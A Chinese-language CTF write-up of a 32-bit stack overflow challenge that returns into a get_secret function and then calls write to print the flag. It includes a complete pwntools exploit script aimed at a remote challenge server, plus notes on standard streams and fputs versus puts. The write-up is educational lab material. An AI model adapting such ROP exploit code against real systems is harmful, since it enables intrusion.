

- [[#依旧第一步先分析IDA反汇编|依旧第一步先分析IDA反汇编]]
	- [[#依旧第一步先分析IDA反汇编#于是思路很明确了，就是栈溢出然后返回到 get_secret 地址|于是思路很明确了，就是栈溢出然后返回到 get_secret 地址]]
- [[#实践|实践]]
	- [[#实践#首先，先返回到 get_secret 地址，将flag值读取到数组|首先，先返回到 get_secret 地址，将flag值读取到数组]]
	- [[#实践#接着，再用puts，printf，write之类的输出函数返回给我们|接着，再用puts，printf，write之类的输出函数返回给我们]]
		- [[#接着，再用puts，printf，write之类的输出函数返回给我们#这里需要注意一个问题|这里需要注意一个问题]]
- [[#exp|exp]]
- [[#标准输出输入错误流：|标准输出输入错误流：]]
- [[#**`_IO_fputs` (glibc 内部实现) 与标准 `puts` 的核心区别：**|**`_IO_fputs` (glibc 内部实现) 与标准 `puts` 的核心区别：**]]
	- [[#**`_IO_fputs` (glibc 内部实现) 与标准 `puts` 的核心区别：**#1. 函数原型与接口|1. 函数原型与接口]]
	- [[#**`_IO_fputs` (glibc 内部实现) 与标准 `puts` 的核心区别：**#2. 换行行为（最关键）|2. 换行行为（最关键）]]
	- [[#**`_IO_fputs` (glibc 内部实现) 与标准 `puts` 的核心区别：**#3. 关系与实现|3. 关系与实现]]
	- [[#**`_IO_fputs` (glibc 内部实现) 与标准 `puts` 的核心区别：**#4. 总结|4. 总结]]


> [!TIP]
> 这里还有另外一种方法，就是利用mprotect的漏洞
> 后期可以试试


# 依旧第一步先分析IDA反汇编

![Pasted image 20260415211027.png](<../pictures/Pasted image 20260415211027.png>)

观测到左侧还有一个挺值得关注的函数

![Pasted image 20260415211054.png](<../pictures/Pasted image 20260415211054.png>)

![Pasted image 20260415211104.png](<../pictures/Pasted image 20260415211104.png>)

这里可以看出这个函数是获取 flag 的

## 于是思路很明确了，就是栈溢出然后返回到 get_secret 地址

- 但是这里有一个问题，我们可以发现这个函数是读取flag到一个char数组的，所以我们还需要靠另一个函数来打印出flag值



# 实践

## 首先，先返回到 get_secret 地址，将flag值读取到数组

## 接着，再用puts，printf，write之类的输出函数返回给我们

### 这里需要注意一个问题

- 我们在这里是没有puts的只有fputs，其实都差不多二者
- 但是我们用fprintf和fputs时，发现值并不会按照预期返回给我们！

> [!ERROR]
> 这里需要特别注意一下，因为fputs和fprintf之类的函数是C库函数，而write是系统调用，它通常不会重置栈环境，或者对栈管理较为宽松，所以选用write才能正常返回值，以后涉及到这类的都优先选择 write，


**write(stdin'0'/stdout'1'/stderr'2',     value,     length)**






![Pasted image 20260415184601.png](<../pictures/Pasted image 20260415184601.png>)




# exp

```python
from pwn import *

context(arch='i386',os='linux',log_level='debug')
p = process('./b')
elf = ELF('./b')
p = remote('node5.buuoj.cn', 28314)
# gdb.attach(p, 'b gets')

flag = 0x080ECA2D
fputs = elf.sym['write']
get_flag = elf.sym['get_secret'] #0x80489A0
exit_addr = 0x0804E660

payload = b'a' * 0x2D
payload += p32(get_flag) + p32(fputs) + p32(exit_addr) + p32(1) + p32(flag) + p32(45)
p.sendline(payload)
p.interactive()

```



# 标准输出输入错误流：

- **0 = stdin**（标准输入）
- **1 = stdout**（标准输出）
- **2 = stderr**（标准错误）

---



# **`_IO_fputs` (glibc 内部实现) 与标准 `puts` 的核心区别：**

## 1. 函数原型与接口

- **`puts(const char *s)`**
    
    - 标准 C 库函数，**固定输出到 `stdout`**
    - 原型：`int puts(const char *s);`
    
- **`_IO_fputs(const char *s, FILE *stream)`**
    
    - glibc 内部实现（对应标准 `fputs`）
    - **可指定任意输出流**（`stdout`/`stderr`/ 文件等）
    - 原型：`int _IO_fputs(const char *s, FILE *stream);`
    

## 2. 换行行为（最关键）

- **`puts`**：**自动在末尾追加 `\n` 换行符**
    
    - `puts("abc")` → 输出：`abc\n`
    
- **`_IO_fputs`**：**不添加任何字符**，原样输出
    
    - `_IO_fputs("abc", stdout)` → 输出：`abc`
    

## 3. 关系与实现

- **`puts` 内部通常调用 `_IO_fputs`**
    
    c
    
    运行
    
    ```
    // 简化实现
    int puts(const char *s) {
        int r = _IO_fputs(s, stdout);
        if (r != EOF) r = _IO_putc('\n', stdout);
        return r;
    }
    ```
    

## 4. 总结

- **`puts`** = `_IO_fputs(s, stdout)` + **自动换行**
- **`_IO_fputs`** = 通用、无换行、可指定流